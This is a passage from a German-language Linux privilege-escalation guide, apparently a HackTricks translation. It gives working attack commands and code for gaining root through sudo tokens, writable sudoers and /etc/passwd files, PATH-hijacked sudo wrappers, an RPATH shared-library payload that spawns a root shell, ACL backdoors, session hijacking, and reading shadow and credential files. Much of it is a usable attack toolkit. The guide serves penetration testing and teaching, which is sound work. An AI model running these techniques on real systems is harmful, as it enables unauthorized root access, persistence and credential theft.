/tmp/sh -p
```

- Der **dritte Exploit** (`exploit_v3.sh`) **erstellt eine sudoers-Datei** , durch die **sudo-Tokens unbegrenzt gültig sind und alle Benutzer sudo verwenden können**.

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<Benutzer>

Wenn Sie **Schreibberechtigungen** für den Ordner oder für eine der darin erstellten Dateien haben, können Sie die Binärdatei [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) verwenden, um **ein sudo-Token für einen Benutzer und eine PID zu erstellen**.\
Wenn Sie beispielsweise die Datei _/var/run/sudo/ts/sampleuser_ überschreiben können und eine Shell als dieser Benutzer mit der PID 1234 haben, können Sie **sudo-Rechte erhalten** , ohne das Passwort zu kennen. Führen Sie dazu Folgendes aus:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

Die Datei `/etc/sudoers` und die Dateien in `/etc/sudoers.d` legen fest, wer `sudo` verwenden darf und wie. Diese Dateien können **standardmäßig nur vom Benutzer root und der Gruppe root gelesen werden**.\
**Wenn** Sie diese Datei **lesen** können, können Sie möglicherweise **interessante Informationen erhalten**. Wenn Sie eine Datei **schreiben** können, können Sie Ihre **Rechte ausweiten**.

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

Wenn Sie Schreibzugriff haben, können Sie diese Berechtigung missbrauchen.

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

Eine weitere Möglichkeit, diese Berechtigungen auszunutzen:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

Es gibt einige Alternativen zur Binärdatei `sudo`, zum Beispiel `doas` für OpenBSD. Denken Sie daran, die Konfiguration unter `/etc/doas.conf` zu überprüfen.

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

Wenn `doas` einen Editor oder Interpreter zulässt, prüfen Sie mögliche Auswege nach GTFOBins-Art:

```bash
doas vim
:!/bin/sh
```

Bei einer `doas`-Regel mit Root-Rechten für das ursprüngliche, Python-basierte `dstat` sollte auch der Plugin-Pfad überprüft werden. Das [Handbuch](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) und der [Quellcode](https://github.com/dstat-real/dstat/blob/master/dstat) führen `/usr/share/dstat/` und `/usr/local/share/dstat/` als Speicherorte für `dstat_*.py`-Plugins auf. Kann der aktuelle Benutzer an einen Speicherort schreiben und darin suchen, der vom installierten Build tatsächlich verwendet wird, kann ein ausgewähltes Plugin mit der RunAs-Identität von `doas` ausgeführt werden. Prüfen Sie die effektive Regel, die Plugin-Suche in diesem Build, die Berechtigungen oder ACLs des Verzeichnisses und seiner übergeordneten Verzeichnisse sowie, ob der Aufrufer ein Plugin auswählen kann; eine `dstat`-Regel oder ein beschreibbares Verzeichnis allein ist lediglich ein Ansatzpunkt. Andere Implementierungen von `dstat` können andere Plugin-Systeme verwenden. Untersuchen Sie Metadaten passiv, ohne ein Plugin zu laden.

### Sudo-Hijacking

Wenn Sie wissen, dass sich ein **Benutzer normalerweise mit einem Rechner verbindet und `sudo`** zur Rechteausweitung verwendet, und Sie eine Shell im Kontext dieses Benutzers erhalten haben, können Sie eine **neue sudo-Datei erstellen** , die Ihren Code als root und anschließend den Befehl des Benutzers ausführt. Ändern Sie dann **den $PATH** des Benutzerkontexts (fügen Sie beispielsweise den neuen Pfad in .bash_profile hinzu), damit beim Ausführen von sudo durch den Benutzer Ihre sudo-Datei ausgeführt wird.

Beachten Sie, dass Sie andere Dateien ändern müssen, um den neuen Pfad hinzuzufügen, wenn der Benutzer eine andere Shell als bash verwendet. Zum Beispiel ändert [sudo-piggyback](https://github.com/APTy/sudo-piggyback) die Dateien `~/.bashrc`, `~/.zshrc` und `~/.bash_profile`. Ein weiteres Beispiel finden Sie unter [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py)

Oder führen Sie etwas Ähnliches aus:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>Gemeinsam genutzte Bibliothek

### ld.so

Die Datei `/etc/ld.so.conf` gibt an, **wo sich die geladenen Konfigurationsdateien befinden**. Typischerweise enthält diese Datei den folgenden Pfad: `include /etc/ld.so.conf.d/*.conf`

Das bedeutet, dass die Konfigurationsdateien aus `/etc/ld.so.conf.d/*.conf` eingelesen werden. Diese Konfigurationsdateien **verweisen auf weitere Ordner** , in denen nach **Bibliotheken** **gesucht** wird. Der Inhalt von `/etc/ld.so.conf.d/libc.conf` lautet beispielsweise `/usr/local/lib`. **Das bedeutet, dass das System in `/usr/local/lib` nach Bibliotheken sucht**.

Wenn ein **Benutzer Schreibberechtigungen** für einen der angegebenen Pfade hat, kann er möglicherweise seine Berechtigungen ausweiten: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, eine beliebige Datei in `/etc/ld.so.conf.d/` oder einen beliebigen Ordner, der in einer Konfigurationsdatei unter `/etc/ld.so.conf.d/*.conf` angegeben ist.\
Sehen Sie auf der folgenden Seite nach, **wie diese Fehlkonfiguration ausgenutzt werden kann** :


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

Wird die Bibliothek nach `/var/tmp/flag15/` kopiert, wird sie vom Programm an diesem Speicherort verwendet, wie in der Variablen `RPATH` angegeben.

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

Erstellen Sie dann mit `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6` eine schädliche Bibliothek in `/var/tmp`

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>Funktionen

Linux-Capabilities stellen einem Prozess eine **Teilmenge der verfügbaren Root-Berechtigungen** bereit. Dadurch werden Root-**Privilegien effektiv in kleinere, eigenständige Einheiten aufgeteilt**. Jede dieser Einheiten kann Prozessen anschließend unabhängig gewährt werden. Dadurch wird der gesamte Satz an Privilegien reduziert und das Risiko einer Ausnutzung verringert.\
Auf der folgenden Seite erfahren Sie **mehr über Capabilities und darüber, wie sie missbraucht werden können**:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>Verzeichnisberechtigungen

In einem Verzeichnis bedeutet das **„Ausführen“-Bit** , dass der betreffende Benutzer mit „**cd**“ in den Ordner wechseln kann.\
Das **„Lesen“-Bit** bedeutet, dass der Benutzer die **Dateien** **auflisten** kann, und das **„Schreiben“-Bit** bedeutet, dass der Benutzer kann neue **Dateien** **löschen** und **erstellen** .

## <span class="translation-source-anchor" id="acls"></span>Zugriffssteuerungslisten

Access Control Lists (ACLs) bilden eine zusätzliche Ebene der frei bestimmbaren Berechtigungen und können die **herkömmlichen ugo/rwx-Berechtigungen außer Kraft setzen**. Diese Berechtigungen ermöglichen eine genauere Kontrolle des Zugriffs auf Dateien oder Verzeichnisse, indem bestimmten Benutzern, die weder Eigentümer noch Gruppenmitglieder sind, Rechte gewährt oder verweigert werden. Diese **Granularität ermöglicht eine präzisere Zugriffsverwaltung**. Weitere Informationen finden Sie [**hier**](https://linuxconfig.org/how-to-manage-acls-on-linux).<sup>[[19]](#references)</sup>

Dem Benutzer „kali“ **Lese- und Schreibberechtigungen** für eine Datei erteilen:

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

Dateien mit bestimmten ACLs im System **abrufen** :

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>Verstecktes ACL-Backdoor in sudoers-Drop-ins

Eine häufige Fehlkonfiguration ist eine Root gehörende Datei in `/etc/sudoers.d/` mit dem Modus `440`, die einem Benutzer mit geringen Berechtigungen dennoch über eine ACL Schreibzugriff gewährt.

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

Wenn Sie etwas wie `user:alice:rw-` sehen, kann der Benutzer trotz restriktiver Modusbits eine sudo-Regel anhängen:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

Dies ist ein ACL-basierter Persistenz-/Rechteausweitungsweg mit erheblichen Auswirkungen, da er bei Prüfungen, die nur `ls -l` verwenden, leicht übersehen wird.

## <span class="translation-source-anchor" id="open-shell-sessions"></span>Offene Shell-Sitzungen

Der sitzungsübergreifende Zugriff auf GNU Screen hängt von der **Konfiguration und ACL der laufenden Sitzung** ab, nicht allein von der Version. In der [GNU-Screen-Dokumentation](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) steht, dass das Programm mit Unterstützung für Mehrbenutzerbetrieb kompiliert werden muss; `multiuser on` und eine Berechtigung über `acladd` oder ein passendes `aclchg` ermöglichen einem anderen Benutzer, die Sitzung aufzurufen. [Das Handbuch verlangt außerdem setuid-root](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html) für die sitzungsübergreifende Suche nach Sitzungen. Ein sichtbarer Socket im Besitz von Root oder eine SUID-`screen`-Binärdatei allein belegt nicht, dass eine Root-Shell aufgerufen werden kann. Vergewissern Sie sich, dass die aktive Sitzung den Mehrbenutzerbetrieb verwendet, der aktuelle Benutzer über effektive Eingabe-/Befehlsberechtigungen verfügt und die Shell in dieser Sitzung als privilegierter Eigentümer ausgeführt wird, bevor Sie dies als Rechteausweitung einstufen.

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>Hijacking von Screen-Sitzungen

**Screen-Sitzungen auflisten**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

![Hijacking von Screen-Sitzungen – Socket-Pfade (manche Systeme stellen den einen als Symlink des anderen bereit): ls /run/screen/ /var/run/screen/ 2 /dev/null](<../../images/image (141).png>)

**An eine Sitzung anhängen**

```bash
screen -dr <session> #The -d is to detach whoever is attached to it
screen -dr 3350.foo #In the example of the image
screen -x [user]/[session id]
```

## <span class="translation-source-anchor" id="tmux-sessions-hijacking"></span>Hijacking von tmux-Sitzungen

Dies war ein Problem bei **älteren tmux-Versionen**. Ich konnte als nicht privilegierter Benutzer keine von root erstellte tmux-Sitzung (v2.1) hijacken.

**tmux-Sitzungen auflisten**

```bash
tmux ls
ps aux | grep tmux #Search for tmux consoles not using default folder for sockets
tmux -S /tmp/dev_sess ls #List using that socket, you can start a tmux session in that socket with: tmux -S /tmp/dev_sess
```

![Socket-Pfade (manche Systeme stellen den einen als Symlink des anderen bereit) – Hijacking von tmux-Sitzungen: tmux -S /tmp/dev sess ls Mit diesem Socket auflisten; du kannst in diesem Socket eine tmux-Sitzung starten …](<../../images/image (837).png>)

**An eine Sitzung anhängen**

```bash
tmux attach -t myname #If you write something in this session it will appears in the other opened one
tmux attach -d -t myname #First detach the session from the other console and then access it yourself

ls -la /tmp/dev_sess #Check who can access it
rw-rw---- 1 root devs 0 Sep  1 06:27 /tmp/dev_sess #In this case root and devs can
# If you are root or devs you can access it
tmux -S /tmp/dev_sess attach -t 0 #Attach using a non-default tmux socket
```

Siehe **Valentine-Box von HTB** als Beispiel.

## SSH

### <span class="translation-source-anchor" id="debian-openssl-predictable-prng---cve-2008-0166"></span>Vorhersehbarer PRNG in Debian OpenSSL – CVE-2008-0166

Schlüssel, die während des historischen Zeitraums der Schwachstelle mit betroffenen Debian- oder davon abgeleiteten OpenSSL-Builds erzeugt wurden, können vorhersehbare Zufallswerte aufweisen; die aktuelle Distribution des Hosts oder eine gepatchte OpenSSL-Version belegt nicht, wie ein älterer Schlüssel erzeugt wurde. Prüfe den **konkreten Schlüssel** anhand einer geeigneten historischen Sperrliste und seiner Herkunft. Das [Handbuch zu `ssh-vulnkey` von Debian](https://manpages.debian.org/wheezy/openssh-client/ssh-vulnkey.1.en.html) beschreibt die Prüfung öffentlicher Schlüssel und von `authorized_keys`, und [DSA-1571-1](https://security-tracker.debian.org/tracker/DSA-1571-1) dokumentiert die OpenSSL-Korrektur. Ein Eintrag in der Datei `authorized_keys` eines privilegierten Kontos ist nur dann ein Ansatzpunkt zur Rechteausweitung, wenn der zugehörige private Schlüssel wiederhergestellt werden kann und die geltende SSH-Richtlinie diesen Schlüssel für das Konto weiterhin akzeptiert; ein schwacher **Host-** Schlüssel ist selbst kein Anmeldezugang. Ersetze kompromittierte Schlüssel und entferne ihre alten Autorisierungen.

### <span class="translation-source-anchor" id="ssh-interesting-configuration-values"></span>Interessante SSH-Konfigurationswerte

- **PasswordAuthentication:** Legt fest, ob die Passwortauthentifizierung zulässig ist. Der Standardwert von OpenSSH upstream ist `yes`; die Distributionskonfiguration kann ihn überschreiben.
- **PubkeyAuthentication:** Legt fest, ob die Authentifizierung mit öffentlichen Schlüsseln zulässig ist. Der Standardwert ist `yes`.
- **PermitEmptyPasswords**: Wenn die Passwortauthentifizierung zulässig ist, legt diese Option fest, ob der Server die Anmeldung bei Konten mit leeren Passwortzeichenfolgen erlaubt. Der Standardwert ist `no`.

### <span class="translation-source-anchor" id="login-control-files"></span>Dateien zur Anmeldekontrolle

Diese Dateien beeinflussen, wer sich anmelden kann und auf welche Weise:

- **`/etc/nologin`**: Wenn die Datei vorhanden ist, verhindert sie Anmeldungen von Nicht-root-Benutzern und gibt ihre Meldung aus.
- **`/etc/securetty`**: schränkt ein, von wo aus sich root anmelden kann (TTY-Zulassungsliste).
- **`/etc/motd`**: Anmeldebanner nach dem Login (kann Informationen zur Umgebung oder Wartung preisgeben).

### <span class="translation-source-anchor" id="permitrootlogin"></span>Root-Anmeldung erlauben

Legt fest, ob sich root per SSH anmelden kann. Der OpenSSH-Standard des Upstream-Projekts lautet `prohibit-password`; die Konfiguration der Distribution kann diesen Wert überschreiben. Mögliche Werte:

- `yes`: root kann sich mit Passwort und privatem Schlüssel anmelden
- `without-password` oder `prohibit-password`: root kann sich nur mit einem privaten Schlüssel anmelden
- `forced-commands-only`: Root kann sich nur mit einem privaten Schlüssel anmelden und nur, wenn die Befehlsoptionen angegeben sind
- `no` : no

### <span class="translation-source-anchor" id="trusted-ssh-user-certificate-authorities"></span>Vertrauenswürdige SSH-Benutzerzertifizierungsstellen

`TrustedUserCAKeys` gibt öffentliche Schlüssel an, denen sshd vertraut, wenn sie **Benutzer** zertifikate signieren. Wenn der entsprechende private CA-Schlüssel für einen Benutzer mit geringeren Berechtigungen lesbar ist, prüfen Sie, wer ein Zertifikat erhalten kann und als welche Kontoprincipals es authentifiziert werden könnte. Mit `AuthorizedPrincipalsFile` oder `AuthorizedPrincipalsCommand` lassen sich zulässige Namen einschränken; wenn keines von beiden konfiguriert ist, muss das Zertifikat den Namen des Zielkontos enthalten. `PermitRootLogin prohibit-password` blockiert die Passwortauthentifizierung für root, kann aber weiterhin die Zertifikatauthentifizierung zulassen. Ein offengelegter Schlüsselpfad allein belegt keinen Zugriff: Prüfen Sie das öffentliche/private Schlüsselpaar, die wirksamen `Match`-Regeln, die Kontorichtlinien, die Schlüssel-Passphrase, den Widerruf und die akzeptierten Signaturalgorithmen. Geben Sie bei der Auflistung keine privaten Schlüsselbytes aus. Siehe das [Handbuch zur OpenSSH-Serverkonfiguration](https://man.openbsd.org/sshd_config#TrustedUserCAKeys).

Ein privater CA-Schlüssel kann auch dann verwendbar sein, wenn er für den aktuellen Benutzer **nicht lesbar ist** , sofern eine Berechtigungsdelegationsregel diesem Benutzer ermöglicht, einen uneingeschränkten [Zertifikatsignierer wie `ssh-keygen -s`](https://man.openbsd.org/ssh-keygen#-s) unter der Identität des Schlüsselinhabers aufzurufen. Gleichen Sie den genau erlaubten Befehl und seine Argumente mit dem Zugriff des Signierkontos auf den Schlüssel, der von der wirksamen sshd-Konfiguration als vertrauenswürdig eingestuften öffentlichen CA, dem für das Zielkonto akzeptierten Principal, der Gültigkeit des Zertifikats und den Anmelderichtlinien des Kontos ab. Ein delegierter Signierbefehl oder eine vertrauenswürdige CA-Datei allein belegt keinen Zugriff auf ein anderes Konto; signieren Sie während einer passiven Erkundung kein Testzertifikat.

Informationen zum separaten CA-Vertrauenspfad pro Konto finden Sie unter [Verwechslung von Trennzeichen bei SSH-Zertifikatsprincipals](../../../network-services-pentesting/pentesting-ssh.md#ssh-certificate-principal-delimiter-confusion).

### <span class="translation-source-anchor" id="authorizedkeysfile"></span>Datei für autorisierte Schlüssel

Gibt Dateien an, die die öffentlichen Schlüssel für die Benutzerauthentifizierung enthalten. Der Wert kann Platzhalter wie `%h` enthalten, die durch das Home-Verzeichnis ersetzt werden. **Sie können absolute Pfade angeben** (beginnend mit `/`) oder **relative Pfade ausgehend vom Home-Verzeichnis des Benutzers**. Zum Beispiel:

```bash
AuthorizedKeysFile    .ssh/authorized_keys access
```

Diese Konfiguration bedeutet: Wenn Sie versuchen, sich mit dem **privaten** Schlüssel des Benutzers „**testusername**“ anzumelden, vergleicht ssh den öffentlichen Schlüssel Ihres Schlüssels mit den Schlüsseln in `/home/testusername/.ssh/authorized_keys` und `/home/testusername/access`

### ForwardAgent/AllowAgentForwarding

Mit SSH-Agent-Weiterleitung können Sie **Ihre lokalen SSH-Schlüssel verwenden, statt Schlüssel** (ohne Passphrasen!) auf Ihrem Server abzulegen. So können Sie per SSH **zu einem Host** **springen** und von dort aus **zu einem weiteren** Host springen **mit dem** **Schlüssel** , der sich auf Ihrem **Ausgangshost** befindet.

Sie müssen diese Option in `$HOME/.ssh.config` wie folgt festlegen:

```
Host example.com
  ForwardAgent yes
```

Beachten Sie, dass der Host auf die Schlüssel zugreifen kann (was ein Sicherheitsproblem darstellt), wenn `Host` jedes Mal `*` ist, wenn der Benutzer zu einem anderen Rechner wechselt.

Die Datei `/etc/ssh_config` kann diese **Optionen** **überschreiben** und diese Konfiguration zulassen oder ablehnen.\
Die Datei `/etc/sshd_config` kann die Weiterleitung von ssh-agent mit dem Schlüsselwort `AllowAgentForwarding` **zulassen** oder **ablehnen** (Standard ist „zulassen“).

Wenn Sie feststellen, dass Agent-Weiterleitung in einer Umgebung konfiguriert ist, lesen Sie die folgende Seite, denn **Sie können sie möglicherweise missbrauchen, um Ihre Berechtigungen zu erweitern**:


{{#ref}}
../../user-information/ssh-forward-agent-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="interesting-files"></span>Interessante Dateien

### <span class="translation-source-anchor" id="profiles-files"></span>Profildateien

Die Datei `/etc/profile` und die Dateien unter `/etc/profile.d/` sind **Skripte, die ausgeführt werden, wenn ein Benutzer eine neue Shell startet**. Wenn Sie also **eine dieser Dateien schreiben oder ändern können, können Sie Ihre Berechtigungen erweitern**.

```bash
ls -l /etc/profile /etc/profile.d/
```

Wenn Sie ein ungewöhnliches Profils script finden, sollten Sie es auf **vertrauliche Informationen** überprüfen.

### <span class="translation-source-anchor" id="passwdshadow-files"></span>Passwd-/Shadow-Dateien

Je nach Betriebssystem können die Dateien `/etc/passwd` und `/etc/shadow` anders heißen oder es kann eine Sicherungskopie geben. Daher empfiehlt es sich, **alle Dateien zu finden** und **zu prüfen, ob Sie sie lesen können** , um festzustellen, **ob sie Hashes enthalten** :

```bash
#Passwd equivalent files
cat /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
#Shadow equivalent files
cat /etc/shadow /etc/shadow- /etc/shadow~ /etc/gshadow /etc/gshadow- /etc/master.passwd /etc/spwd.db /etc/security/opasswd 2>/dev/null
```

In manchen Fällen finden Sie **Passwort-Hashes** in der Datei `/etc/passwd` (oder einer entsprechenden Datei).

```bash
grep -v '^[^:]*:[x\*]' /etc/passwd /etc/pwd.db /etc/master.passwd /etc/group 2>/dev/null
```

### <span class="translation-source-anchor" id="writable-etcpasswd"></span>Beschreibbare Datei /etc/passwd

Erzeugen Sie zunächst mit einem der folgenden Befehle ein Passwort.

```
openssl passwd -1 -salt hacker hacker
mkpasswd -m SHA-512 hacker
python2 -c 'import crypt; print crypt.crypt("hacker", "$6$salt")'
```

Fügen Sie anschließend den Benutzer `hacker` hinzu und legen Sie das generierte Passwort fest.

```
hacker:GENERATED_PASSWORD_HERE:0:0:Hacker:/root:/bin/bash
```

Zum Beispiel: `hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0:Hacker:/root:/bin/bash`

Nun können Sie den Befehl `su` mit `hacker:hacker` verwenden.

Alternativ können Sie mit den folgenden Zeilen einen Dummy-Benutzer ohne Passwort hinzufügen.\
WARNUNG: Dadurch kann die aktuelle Sicherheit des Rechners beeinträchtigt werden.

```
echo 'dummy::0:0::/root:/bin/bash' >>/etc/passwd
su - dummy
```

HINWEIS: Auf BSD-Systemen befindet sich `/etc/passwd` unter `/etc/pwd.db` und `/etc/master.passwd`; außerdem wird `/etc/shadow` in `/etc/spwd.db` umbenannt.

Sie sollten prüfen, ob Sie **in bestimmte vertrauliche Dateien schreiben** können. Können Sie beispielsweise in eine **Konfigurationsdatei eines Dienstes** schreiben?

```bash
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' 2>/dev/null | grep -v '/proc/' | grep -v $HOME | sort | uniq #Find files owned by the user or writable by anybody
for g in `groups`; do find \( -type f -or -type d \) -group $g -perm -g=w 2>/dev/null | grep -v '/proc/' | grep -v $HOME; done #Find files writable by any group of the user
```

Wenn der Rechner beispielsweise einen **Tomcat** -Server ausführt und Sie die **Dienstkonfigurationsdatei von Tomcat unter /etc/systemd/ ändern** können, können Sie die folgenden Zeilen ändern:

```
ExecStart=/path/to/backdoor
User=root
Group=root
```

Ihre Hintertür wird beim nächsten Start von Tomcat ausgeführt.

### <span class="translation-source-anchor" id="check-folders"></span>Verzeichnisse überprüfen

Die folgenden Verzeichnisse können Sicherungskopien oder interessante Informationen enthalten: **/tmp**, **/var/tmp**, **/var/backups, /var/mail, /var/spool/mail, /etc/exports, /root** (Auf das letzte Verzeichnis können Sie wahrscheinlich nicht zugreifen, aber versuchen Sie es.)

```bash
ls -a /tmp /var/tmp /var/backups /var/mail/ /var/spool/mail/ /root
```

### <span class="translation-source-anchor" id="weird-locationowned-files"></span>Ungewöhnliche Speicherorte/Dateien im Besitz des Benutzers

```bash
#root owned files in /home folders
find /home -user root 2>/dev/null
#Files owned by other users in folders owned by me
for d in `find /var /etc /home /root /tmp /usr /opt /boot /sys -type d -user $(whoami) 2>/dev/null`; do find $d ! -user `whoami` -exec ls -l {} \; 2>/dev/null; done
#Files owned by root, readable by me but not world readable
find / -type f -user root ! -perm -o=r 2>/dev/null
#Files owned by me or world writable
find / '(' -type f -or -type d ')' '(' '(' -user $USER ')' -or '(' -perm -o=w ')' ')' ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
#Writable files by each group I belong to
for g in `groups`;
      do printf "  Group $g:\n";
      find / '(' -type f -or -type d ')' -group $g -perm -g=w ! -path "/proc/*" ! -path "/sys/*" ! -path "$HOME/*" 2>/dev/null
      done
done
```

### <span class="translation-source-anchor" id="modified-files-in-last-mins"></span>In den letzten Minuten geänderte Dateien

```bash
find / -type f -mmin -5 ! -path "/proc/*" ! -path "/sys/*" ! -path "/run/*" ! -path "/dev/*" ! -path "/var/lib/*" 2>/dev/null
```

### <span class="translation-source-anchor" id="sqlite-db-files"></span>SQLite-Datenbankdateien

```bash
find / -name '*.db' -o -name '*.sqlite' -o -name '*.sqlite3' 2>/dev/null
```

Bei lesbaren Anwendungsdatenbanken sollten Sie Tabellen- und Spaltennamen auf Benutzernamen und Passwort-Hashes untersuchen. Einen Hash zu finden, sein Passwort wiederherzustellen und seine Wiederverwendung für ein lokales Konto nachzuweisen, sind getrennte Schritte; eine allgemeine 32-stellige hexadezimale Zeichenfolge reicht nicht aus, um auf MD5 oder Kontozugriff zu schließen.

### <span class="translation-source-anchor" id="_history-sudo_as_admin_successful-profile-bashrc-httpdconf-plan-htpasswd-git-credentials-rhosts-hostsequiv-dockerfile-docker-composeyml-files"></span>\*\_Dateien wie history, .sudo_as_admin_successful, profile, bashrc, httpd.conf, .plan, .htpasswd, .git-credentials, .rhosts, hosts.equiv, Dockerfile, docker-compose.yml

```bash
find / -type f \( -name "*_history" -o -name ".sudo_as_admin_successful" -o -name ".profile" -o -name "*bashrc" -o -name "httpd.conf" -o -name "*.plan" -o -name ".htpasswd" -o -name ".git-credentials" -o -name "*.rhosts" -o -name "hosts.equiv" -o -name "Dockerfile" -o -name "docker-compose.yml" \) 2>/dev/null
```

Wenn ein lesbarer Shell-Verlauf einen `sudo`-Befehl enthält, auf den eine kurze, passwortähnliche Zeile folgt, prüfen Sie die umgebenden Zeilen manuell. Ein an der normalen `sudo`-Eingabeaufforderung eingegebenes Passwort wird nicht im Shell-Verlauf gespeichert; eine nachfolgende Zeile ist lediglich eine mögliche versehentliche Shell-Eingabe und kein Beleg für ein gültiges Passwort. Der Marker `.sudo_as_admin_successful` dokumentiert eine frühere Verwendung, nicht die aktuelle Berechtigung.

### <span class="translation-source-anchor" id="hidden-files"></span>Versteckte Dateien

```bash
find / -type f -iname ".*" -ls 2>/dev/null
```

### <span class="translation-source-anchor" id="scriptbinaries-in-path"></span>**Skripte/Binärdateien im PATH**

```bash
for d in `echo $PATH | tr ":" "\n"`; do find $d -name "*.sh" 2>/dev/null; done
for d in `echo $PATH | tr ":" "\n"`; do find $d -type f -executable 2>/dev/null; done
```

### <span class="translation-source-anchor" id="web-files"></span>**Webdateien**

```bash
ls -alhR /var/www/ 2>/dev/null
ls -alhR /srv/www/htdocs/ 2>/dev/null
ls -alhR /usr/local/www/apache22/data/
ls -alhR /opt/lampp/htdocs/ 2>/dev/null
```

### <span class="translation-source-anchor" id="backups"></span>**Sicherungen**

Untersuchen Sie lesbare Dateien in Sicherungsverzeichnissen sowie Dateien, deren **Namen** `backup` enthalten: Auch ein Archiv mit einem undurchsichtigen Namen oder einer verschlüsselten Dateiendung kann alte Anwendungsdaten offenlegen. Ein verschlüsseltes Archiv ist lediglich ein möglicher Offenlegungskandidat. Die Wiederherstellung des Passworts, die Untersuchung des Inhalts, die Wiederherstellung eines Anwendungshashes und die Wiederverwendung dieses Passworts für ein Unix-Konto sind getrennte Schritte, die überprüft werden müssen; ein Hash in einem Archiv weist keinen lokalen Login nach.

Lesbare Sicherungen virtueller Maschinen verdienen dieselbe Prüfung. Eine VirtualBox-Konfiguration `.vbox` kann angehängte `.vdi`-Images erkennen lassen und Metadaten zu verschlüsselten Festplattenschlüsseln enthalten; [VirtualBox dokumentiert, dass der verschlüsselte Datenschlüssel in der VM-Konfiguration gespeichert wird](https://docs.oracle.com/en/virtualization/virtualbox/7.0/user/AdvancedTopics.html). Sowohl die Konfiguration als auch das Image müssen zugänglich sein, bevor eine Offline-Prüfung der Festplatte möglich ist. Ein Gast-Volume kann eine eigene [LUKS-Verschlüsselungsschicht](https://gitlab.com/cryptsetup/cryptsetup/-/blob/main/man/cryptsetup.8.adoc) haben, für die ein separater Schlüssel erforderlich ist. Selbst nach einer autorisierten Entschlüsselung können alte Skripte oder Konfigurationen ein Passwort enthalten; stellen Sie fest, ob die Zugangsdaten für ein Host-Konto noch gültig sind und ob dessen effektive `sudo`-Richtlinie einen privilegierten Befehl erlaubt, bevor Sie dies als lokale Rechteausweitung bezeichnen. Erfassen Sie Pfade und Berechtigungen, ohne Images während der passiven Bestandsaufnahme zu kopieren, zu entschlüsseln oder einzuhängen.

Wenn Sie ein lesbares Archiv untersuchen, listen Sie vor dem Entpacken zunächst die Namen der enthaltenen Dateien auf: Es können versteckte Authentifikator-Dateien, Wiederherstellungscodes oder SSH-Schlüssel vorhanden sein, auch wenn die aktiven Kopien geschützt sind. Dateinamen sind lediglich ein Hinweis; überprüfen Sie das Material und eine etwaige Wiederverwendung für Konten getrennt.

